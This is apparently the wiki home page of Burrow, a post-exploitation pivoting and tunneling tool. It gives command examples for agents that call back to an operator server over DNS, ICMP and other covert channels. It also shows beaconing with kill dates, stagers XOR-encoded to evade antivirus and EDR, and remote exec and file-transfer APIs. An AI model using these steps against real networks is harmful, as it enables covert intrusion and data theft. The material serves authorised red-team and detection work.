# Burrow Wiki

Burrow is a multi-transport network pivoting and tunneling tool for post-exploitation. A single static Go binary (`burrow`) provides all pivoting methods — SOCKS5, port forwards, reverse tunnels, TUN, TAP, HTTP tunneling, pivot chains, and relay — over eight transports (raw TLS, WebSocket, DNS, DoH, ICMP, HTTP, gRPC, QUIC), with built-in encryption, TUI, and WebUI. A smaller stager binary is available for initial access.

Burrow unifies techniques pioneered by [ligolo-ng](https://github.com/nicocha30/ligolo-ng) (TUN/TAP pivoting), [chisel](https://github.com/jpillora/chisel) (single-binary reverse tunneling and proxy chaining), [dnscat2](https://github.com/iagox86/dnscat2) (DNS tunneling), [ptunnel-ng](https://github.com/aintel/ptunnel-ng) (ICMP tunneling), [reGeorg](https://github.com/sensepost/reGeorg)/[Neo-reGeorg](https://github.com/L-codes/Neo-reGeorg) (HTTP tunneling), [pivotnacci](https://github.com/blackarrowsec/pivotnacci) (WAF-evasive HTTP tunneling), [rpivot](https://github.com/klsecs/rpivot) (reverse HTTP pivot), [tun2socks](https://github.com/xjasonlyu/tun2socks) (TUN-to-SOCKS conversion), [SocksOverRDP](https://github.com/nccgroup/SocksOverRDP) (constrained-channel SOCKS), and [ngrok](https://ngrok.com) (developer-friendly reverse tunnels) into one cross-platform tool.

## Architecture at a Glance

```
YOUR MACHINE (server)                         TARGET NETWORK
┌──────────────────────┐                      ┌──────────────────────┐
│                      │   Encrypted tunnel   │                      │
│  burrow server ──────┼──────────────────────┼──── burrow agent    │
│  (TUI / WebUI)       │   (yamux multiplexed) │     (on pivot)      │
│                      │                      │                      │
│  ┌──────────────────┐ │                      │  ┌─────────────────┐ │
│  │ Your tools:      │ │                      │  │ Internal hosts: │ │
│  │ nmap, responder, │ │                      │  │ DC, web apps,   │ │
│  │ ntlmrelayx,     │ │                      │  │ file servers    │ │
│  │ proxychains     │ │                      │  └─────────────────┘ │
│  └──────────────────┘ │                      │                      │
└──────────────────────┘                      └──────────────────────┘
```

## The Two Decisions

Every Burrow deployment requires exactly two decisions:

1. **Transport** — How the agent reaches your server (the road). See [Transports](Transports.md).
2. **Pivoting Method** — How your tools reach internal targets (the vehicle). See [Pivoting Methods](Pivoting-Methods.md).

These are independent — any transport works with any pivoting method.

## Binaries

| Binary | Purpose | Size | Capabilities | Transports |
|--------|---------|------|-------------|------------|
| `burrow` | Server + agent + all tools | ~23 MB | Everything: TUI, WebUI, TUN, TAP, SOCKS5/rSOCKS5, relay chaining, scan, topology, mcp-server | `raw`, `ws`, `dns`, `doh`, `icmp`, `http`, `grpc`, `quic`, `stdio` |
| `stager` | Minimal first-stage agent | ~6.5 MB | Connect, dynamic `local` forwards, exec, file transfer, `sleep`, `MsgDie`, signed `upgrade`, mTLS | `raw`, `ws` only |

Both are static Go binaries (`CGO_ENABLED=0`). The `burrow` binary runs as `burrow server`, `burrow agent`, `burrow mcp-server`, etc. Use `burrow payload gen` (offline CLI) or the WebUI Payload Gen panel to compile and embed mTLS credentials directly into a stager binary.

> **Stager limitation:** The stager only supports `raw` and `ws` transports and does not include TUN/TAP or SOCKS5. For DNS, DoH, ICMP, HTTP, gRPC, QUIC, STDIO, TUN/TAP, or SOCKS5, use the full `burrow` binary (or `upgrade` the stager session in-memory).

## Transports (Getting Out)

How the agent's traffic exits the target network.

| Transport | Server | Agent | Encryption | Root? |
|-----------|--------|-------|------------|-------|
| **Raw TCP/TLS** | `burrow server` | `burrow agent -c IP:11601 --fp FP` | TLS / mTLS | No |
| **WebSocket** | `burrow server -t ws` | `burrow agent -c IP:443 -t ws --fp FP` | TLS / mTLS | No |
| **DNS** | `burrow server -t dns -l 0.0.0.0:53` | `burrow agent -c tunnel.domain.com:53 -t dns` | E2E ChaCha20-Poly1305 | No |
| **DoH** | *(uses DNS server)* | `burrow agent -c tunnel.domain.com:53 -t doh` | DoH HTTPS + E2E ChaCha20-Poly1305 | No |
| **ICMP** | `sudo burrow server -t icmp -l 0.0.0.0` | `sudo burrow agent -c IP -t icmp` | E2E ChaCha20-Poly1305 | Yes (both) |
| **HTTP** | `burrow server -t http -l 0.0.0.0:443` | `burrow agent -c IP:443 -t http --fp FP` | TLS / mTLS | No |
| **gRPC** | `burrow server -t grpc -l 0.0.0.0:443` | `burrow agent -c IP:443 -t grpc --fp FP` | TLS / mTLS (HTTP/2) | No |
| **QUIC** | `burrow server -t quic -l 0.0.0.0:4433` | `burrow agent -c IP:4433 -t quic --fp FP` | TLS 1.3 (required) | No |
| **STDIO** | *(bridged to `--no-tls` server)* | `burrow agent --stdio` | Transport-dependent | No |

> Server and agent must use compatible transports. DoH is agent-side only — the server uses `--transport dns`. DNS, DoH, and ICMP frame packets over a shared sliding-window ARQ shim (`reliable`) and negotiate automatic E2E X25519 + ChaCha20-Poly1305 encryption by default (omit `--no-tls`). The agent supports comma-separated transports for automatic fallback: `--transport "ws,dns"`. See [Transports](Transports.md).

## Pivoting Methods (Reaching Targets)

How your tools' traffic reaches internal hosts through the agent.

| Method | Layer | Root needed | What it gives you | Start |
|--------|-------|-------------|-------------------|-------|
| **SOCKS5** | TCP/UDP (L4) | None | Proxy for tools via proxychains / `burrow proxify` | `Ctrl+S` in TUI, or `burrow proxy socks5` |
| **Port Forward** | TCP/UDP (L4) | None | Forward specific ports (`local`, `remote`, `relay`) | `t` in TUI, or `burrow tunnel local/remote -p tcp\|udp` |
| **Reverse Forward** | TCP (L4) | None | Target connects outbound to an mTLS-authenticated yamux controller | `burrow tunnel reverse` (`-l`/`--expose` + `-c`/`-r`) |
| **TUN** | IP (L3) | Server only (Linux) | Full IP: TCP + UDP + ICMP. No proxychains | `Ctrl+T` in TUI, or `tun start` in session |
| **TAP** | Ethernet (L2) | Server + Agent | Raw L2 Ethernet frames | `Ctrl+A` in TUI, or `tap start` in session |
| **HTTP Tunnel** | TCP (L4) | None | SOCKS5 over HTTP when inbound only is reachable | `burrow tunnel server` + `burrow tunnel client` |
| **Agent Relay Chain** | TCP (L4) | None | Multi-hop agent-to-agent session chaining (`0x08`) | `Direction: relay` tunnel on parent session |
| **Pivot Chain** | TCP (L4) | None | Multi-hop SOCKS5 chain | `C` in TUI, or `burrow pivot` |
| **Relay** | Any | None | Socat-style bidirectional relay | `burrow relay` |

> **Root clarification:** TUN needs root on your machine (the Linux server) only — gvisor netstack runs on the server and opens per-connection `StreamTUNConn` (`0x06`) yamux streams to the agent. TAP needs root/admin on **both sides**. ICMP transport also requires raw-socket privileges on both sides.

## Command Reference

### Core (Server, Agent & MCP)

| Command | Purpose | Key Flags |
|---------|---------|-----------|
| `burrow server` | Start pivot server (accepts agents) | `-l`, `-t`, `--no-tls`, `--mtls`, `--http-path`, `--cert`, `--key`, `--tui`, `--webui`, `--mcp-api`, `--api-token`, `--operators-file`, `--log-file`, `--daemon`, `--config` |
| `burrow agent` | Connect to server from target | `-c`, `-t`, `--fp`, `--client-cert`, `--client-key`, `--ca`, `--token`, `--http-path`, `--host-header`, `--sni`, `--header`, `--poll-jitter`, `--no-tls`, `--stdio`, `--proxy-*`, `--max-retries`, `--beacon`, `--kill-date`, `--schedule`, `--config` |
| `burrow payload gen` | Offline CLI compiler for mTLS-embedded stager | `--server/-s`, `--transport/-t` (`raw`/`ws`), `--os`, `--arch`, `--expiry`, `--output/-o`, `--garble` |
| `burrow mcp-server` | Native Go stdio MCP server (REST API backed) | `--api-url`, `--allow-write` (`BURROW_API_URL`, `BURROW_API_TOKEN`) |

### Session Management

| Command | Purpose |
|---------|---------|
| `burrow session list` | List connected agents |
| `burrow session info ID` | Show session details |
| `burrow session use ID` | Interactive session REPL |
| `burrow session hosts ID --subnet CIDR` | Scan subnet via session and generate `/etc/hosts` entries |
| `burrow session sleep / rsocks5 / exec / download / upload / upgrade / label` | Non-interactive session operations |

### Remote Agent Commands

The server can send commands to connected agents via the REST API or TUI:

| Command | API Endpoint | What It Does |
|---------|-------------|--------------|
| Sleep | `POST /api/sessions/{id}/sleep` | Disconnect agent for N seconds (with jitter), then reconnect |
| Upgrade | `POST /api/sessions/{id}/upgrade` | Push an Ed25519-signed binary upgrade (in-memory `memfd_create` on Linux) |
| Disconnect | `DELETE /api/sessions/{id}` | Tear down server session state (agent may reconnect) |
| Permanent Kill | `POST /api/sessions/{id}/kill` | Send `MsgDie` and tear down session (agent exits permanently) |
| Exec | `POST /api/sessions/{id}/exec` | Execute a command on the agent and return output |
| Download | `POST /api/sessions/{id}/download` | Download a file from the agent |
| Upload | `POST /api/sessions/{id}/upload` | Upload a file to the agent (also `/upload-chunked`, up to 64 MB) |

### Pivoting

| Command | Purpose | Key Flags |
|---------|---------|-----------|
| `burrow proxy socks5` | Standalone local SOCKS5 proxy | `-l`, `--auth` |
| `burrow proxy http` | Standalone HTTP forward/CONNECT proxy | `-l`, `--auth` |
| `burrow proxy dns` | DNS forwarding proxy (optional SOCKS5 upstream) | `-f`, `-s`, `-l` |
| `burrow proxify` | Run command through SOCKS5 (Linux netns / `LD_PRELOAD` / env) | `-s`, `--no-dns`, `--dns-forward`, `--next-hop`, `--allow-env-only`, `-q` |
| `burrow tunnel local` | Local port forward (TCP/UDP) | `-l`, `-r`, `-p tcp\|udp` |
| `burrow tunnel remote` | Standalone port forward (TCP/UDP) | `-l`, `-r`, `-p tcp\|udp` |
| `burrow tunnel reverse` | mTLS-authenticated yamux reverse tunnel (controller + agent) | `-l`, `--expose`, `--cert`, `--key`, `--client-ca`, `--client-fp` (controller) / `-c`, `-r`, `--client-cert`, `--client-key`, `--fp` (agent) |
| `burrow tunnel server` | HTTP tunnel server | `-l`, `-k` (required), `--path`, `-B`/`--basic` |
| `burrow tunnel client` | HTTP tunnel client → local SOCKS5 | `-c`, `-l`, `-k`, `--header`, `-B`/`--basic` |
| `burrow pivot` | Multi-hop SOCKS5 pivot chain | `--target`, `-p`, `--hop`, `--local-port` |
| `burrow relay` | Socat-style bidirectional relay | `--no-tls` (TLS on by default) |

### Scanning & Discovery

| Command | Purpose |
|---------|---------|
| `burrow scan -s SUBNET` | Network enumeration (`-p`, `--timeout 2s`, `--concurrency 64`, `-v`/`-vv`/`-vvv`) |
| `burrow topology` | Show recursive multi-hop pivot infrastructure (`--api-url`, `--api-token`, `--no-tls`) |

### Agent Operational Flags

These control the agent's behavior during engagements:

| Flag | Default | Purpose |
|------|---------|---------|
| `--max-retries` | `3` | Max reconnection attempts. `0` = infinite. |
| `--beacon` | `0` | Disconnect between sessions. `30s` or `2m` for low-and-slow. |
| `--kill-date` | — | Self-destruct after this time. RFC3339 format. |
| `--schedule` | — | Only connect during hours: `08:00-18:00`. |

Example — beaconing agent with kill date and schedule:
```bash
./burrow agent -c 10.0.0.1:443 -t ws \
  --fp AB:CD:EF:01 --max-retries 10 \
  --beacon 2m --schedule 08:00-18:00 \
  --kill-date 2026-04-15T18:00:00Z
```

### Stager (Minimal Agent)

The recommended approach is `burrow payload gen` — it compiles a stager with mTLS certificates embedded and XOR-encoded for AV/EDR evasion:

```bash
# Generate a stager with mTLS certs embedded (72h cert validity)
burrow payload gen --server 10.0.0.1:11601 --os linux --arch amd64

# Generate for Windows with a 24h cert
burrow payload gen --server 10.0.0.1:11601 --os windows --arch amd64 --expiry 24h

# On target — just run it, no flags needed (server + certs embedded)
./burrow-agent-linux-amd64
```

If Go is unavailable or you need a no-mTLS stager, build manually:

```bash
CGO_ENABLED=0 go build -ldflags="-s -w \
  -X main.defaultServer=10.0.0.1:11601 \
  -X main.defaultFingerprint=AB:CD:EF:01" \
  -o stager ./cmd/stager/

# Start server — starts plain TLS until payload gen is run
burrow server --listen 0.0.0.0:11601

# On target — just run it (no client cert, connects with fingerprint pin)
./stager
```

The stager connects, runs commands, and creates port forwards. It has no TUI, no TUN, no SOCKS5, no scanning — that all happens on the server side. See [mTLS](mTLS.md) for the full payload generation reference.

## Encryption and Authentication

All traffic is encrypted by default regardless of transport:

- **TLS / mTLS (`raw`, `ws`, `http`, `grpc`, `quic`):** Server presents an Ed25519 self-signed certificate (pinned via 4-byte short fingerprint `--fp AB:CD:EF:01`). Enable mTLS at startup with `burrow server --mtls`, or lazily upgrade running TLS listeners via the WebUI Payload Gen panel (`POST /api/payload/gen`). Standalone `burrow agent` connects under mTLS with `--client-cert`, `--client-key`, and `--ca`.
- **Cleartext transports (`dns`, `doh`, `icmp`):** Framed over the shared sliding-window ARQ shim (`reliable`) and protected by an automatic ephemeral **X25519 + directional HKDF-SHA256 + ChaCha20-Poly1305** E2E handshake (`BC01`) unless `--no-tls` is passed.
- **HMAC challenge-response (`dns`, `doh`, `icmp`):** When server mTLS/auth is active, the server sends a 16-byte challenge and verifies `HMAC-SHA256(token, challenge)` (`burrow agent --token <base64-32B>`) — the raw token is never transmitted on the wire.

Three security modes (strictest to most permissive):
1. **mTLS** (`burrow server --mtls` or after WebUI `POST /api/payload/gen`) — CA-signed client cert required on TLS transports; HMAC challenge-response required on DNS/DoH/ICMP
2. **TLS / E2E Default** — Server cert + fingerprint pin on TLS transports; ephemeral X25519 + ChaCha20-Poly1305 on DNS/DoH/ICMP
3. **Plaintext** (`--no-tls`) — Disables TLS and E2E encryption (testing or pre-encrypted pipes such as `--stdio` over SSH)

See [mTLS](mTLS.md) for the full security model and [Architecture](Architecture.md) for technical details.

## Wiki Pages

| Page | What It Covers | When to Read |
|------|---------------|-------------|
| [Quick Start](Quick-Start.md) | Build, deploy, and start pivoting in 5 minutes | First time |
| [Transports](Transports.md) | Full setup guides per transport — server/agent commands, DNS zones, TLS, detection profiles | Choosing how to get traffic out |
| [Pivoting Methods](Pivoting-Methods.md) | SOCKS5, port forwards, TUN, TAP, HTTP tunnel, pivot chains — when, why, and how | Choosing how to reach targets |
| [Reverse SOCKS5](Reverse-SOCKS5.md) | Agent-side SOCKS5 listener, on-demand SOCKS5 without local proxy setup | When the operator needs SOCKS5 without running a local server |
| [Proxy Evasion](Proxy-Evasion.md) | NTLM proxy auth, HTTP CONNECT through corporate proxies | When the target requires outbound proxy authentication |
| [Proxify](Proxify.md) | Transparent proxying via network namespace (root) or LD_PRELOAD (non-root) | When you need tools to route through SOCKS5 without proxychains |
| [DNS Proxy](DNS-Proxy.md) | DNS forwarding through SOCKS5 agent session | When proxify needs DNS resolution through the tunnel |
| [Hosts Discovery](Hosts-Discovery.md) | Scan and generate /etc/hosts entries from agent sessions | When you want automatic host file management |
| [STDIO Transport](STDIO-Transport.md) | Using stdin/stdout as transport for SSH ProxyCommand and container exec | When you need to tunnel through SSH without opening ports |
| [Daemon Mode](Daemon-Mode.md) | Running the server as a background daemon or systemd service | For persistent server deployments |
| [Auto-Bind](Auto-Bind.md) | Automatic SOCKS5/TUN startup when agents connect | Reducing manual setup after agent connection |
| [Configuration](Configuration.md) | YAML config files for server and agent, auto-bind rules | Setting up config-driven deployments |
| [Engagement Patterns](Engagement-Patterns.md) | Real-world scenarios: AD attacks, DMZ pivots, restrictive egress, tool compatibility | Planning your engagement |
| [TUI Reference](TUI-Reference.md) | Every keybinding and status indicator | While using the TUI |
| [mTLS](mTLS.md) | Mutual TLS security model, `burrow payload gen`, CA lifecycle, DNS/ICMP token auth | Setting up secure agent deployment |
| [Architecture](Architecture.md) | Sessions, yamux multiplexing, encryption, data flow | Understanding how it works |
| [Troubleshooting](Troubleshooting.md) | Connection issues, SOCKS5 problems, TUN/TAP fixes | When something doesn't work |
